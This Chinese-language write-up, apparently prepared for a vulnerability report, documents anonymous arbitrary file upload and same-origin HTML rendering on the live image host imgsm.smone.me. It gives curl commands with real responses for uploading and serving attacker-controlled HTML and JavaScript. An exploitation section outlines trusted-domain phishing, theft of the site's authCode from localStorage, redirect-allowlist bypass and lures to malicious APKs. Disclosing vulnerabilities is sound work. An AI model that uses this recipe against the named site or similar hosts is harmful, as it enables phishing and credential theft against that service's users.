# Sanyue ImgHub（SM ONE IMAGE）imgsm 域：匿名任意文件上传 + HTML 同源渲染

## 1. 结论

`POST /upload?serverCompress=true` 不要求任何认证（无 Cookie / Authorization / authCode），
不校验扩展名与声明 Content-Type，落盘后由 `GET /file/<ms>_<filename>` 公开匿名读取。
上传 `.html` 时回读响应为：

```
HTTP/1.1 200
content-type: text/html
content-disposition: inline; filename="xxx.html"
access-control-allow-origin: *
```

即浏览器会在 **imgsm 受信域** 内执行该 HTML 里的任意 JS → 受信域钓鱼页托管、
读取该源 `localStorage` 中的 `authCode` / 会话材料并外带。

边界：无脚本解析后端，**不构成 RCE**；价值在"受信域托管 + 同源凭据读取"。
站点的管理面 `/api/manage/check` 无凭据返回 `401 You need to login.`，
说明不是"整站无鉴权"，唯独上传与静态回读放行 —— 这点必须在报告里写清，否则定级会被质疑。

## 2. 前置条件

- `https://imgsm.smone.me` 公网可达（Cloudflare 前置不影响）。
- 无需账号、无需 Token、无需同源 Referer。
- 执行机有系统代理时必须 `--noproxy '*'`，否则可能命中代理侧缓存/502 污染判定。

## 3. 复现（四步，全部 curl）

### 3.1 匿名上传文本，拿真实落盘路径

```bash
printf 'smone-probe-11301' > probe.txt
curl -sS --noproxy '*' -i -X POST 'https://imgsm.smone.me/upload?serverCompress=true' \
  -F 'file=@probe.txt;filename=probe11301.txt;type=text/plain'
```

实测回显：

```
HTTP/2 200
content-type: application/json

[{"src":"/file/1794523521636_probe11301.txt"}]
```

文件名被服务端加毫秒时间戳前缀（`<ms>_<原名>`），扩展名保留。
**必须用响应里的 src**，不要自己拼时间戳。

### 3.2 回读确认公开匿名可读

```bash
curl -sS --noproxy '*' -i 'https://imgsm.smone.me/file/1794523521636_probe11301.txt'
```

```
HTTP/2 200
content-type: text/plain
access-control-allow-origin: *
content-disposition: inline; filename="probe11301.txt"

smone-probe-11301
```

### 3.3 上传 HTML（扩展名未被过滤）

```bash
cat > probe.html <<'EOF'
<html><body><script>document.title="SMONE_PROBE_11301"</script>probe</body></html>
EOF
curl -sS --noproxy '*' -X POST 'https://imgsm.smone.me/upload?serverCompress=true' \
  -F 'file=@probe.html;filename=probe11301.html;type=text/html'
```

```
HTTP/2 200
[{"src":"/file/1794523543941_probe11301.html"}]
```

### 3.4 回读确认同源渲染（定级依据）

```bash
curl -sS --noproxy '*' -i 'https://imgsm.smone.me/file/1794523543941_probe11301.html'
```

```
HTTP/2 200
content-type: text/html
content-disposition: inline; filename="probe11301.html"

<html><body><script>document.title="SMONE_PROBE_11301"</script>probe</body></html>
```

浏览器打开该 URL，`document.title` 被改写 → JS 在 `imgsm.smone.me` 源内执行成立。

### 3.5 反证（写报告必带）

```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' 'https://imgsm.smone.me/api/manage/check'
# 401  + "You need to login."
```

## 4. 判据清单

| 判据 | 期望 | 说明 |
|---|---|---|
| 上传响应 | 200 + `[{"src":"/file/..."}]` | JSON 数组，字段名 `src` |
| 回读状态 | 200 且正文与上传字节一致 | 证明无鉴权、无转码 |
| 关键头 | `content-type: text/html` **且** `content-disposition: inline` | 只有 inline 才渲染；attachment 只下载 |
| 执行验证 | 浏览器内 `document.title` 被改写 / 发起可控外带请求 | 才算"同源 JS 执行"成立 |
| 对照 | `/api/manage/check` → 401 | 排除"整站裸奔"误判 |

## 5. 失败常见原因

- **400 / 空响应**：字段名不是 `file`；或用了 JSON body（必须 multipart）。
- **415**：实例严格比对声明 Content-Type，逐一对齐 `text/html` 重试。
- **502 / 连接被改写**：本机系统代理接管 → `--noproxy '*'`。
- **回读头是 `attachment`**：该实例/该扩展名强制下载 → 降级为"任意文件托管"（诱导下载、内容投毒），不宣称同源 XSS。
- **前台 shell 后看不到执行**：别用 `curl` 的响应判断浏览器行为，用 headless Chrome 或真实浏览器看 `document.title` / 控制台。

## 6. 影响与后续利用

1. **受信域钓鱼**：登录页伪造放在 `imgsm.smone.me/file/...html`，域名带品牌信任，绕过邮件/IM 域名黑名单。
2. **同源凭据窃取**：该源 `localStorage` 里的 `authCode`（SM ONE 体系的上传/管理授权码）可被读出外带，用于接管受该 authCode 保护的上传/管理面。
3. **跳转白名单绕过**：需要"可信域落地页"的 OAuth/回调/短信验证链路，可用此 URL 作为 redirect_landing。
4. **文件托管滥用**：任意扩展名（txt/json/svg/zip）都能匿名公开托管，可用于投放配置、恶意 APK 引导页。

## 7. 清理

上传的文件可通过 `/file/` 路径持续访问；测试后不保证可删除（无对应删除接口被验证）。
生产验证时只上传无敏感内容的探针，并在报告中列出已落盘 URL 供运营方清理。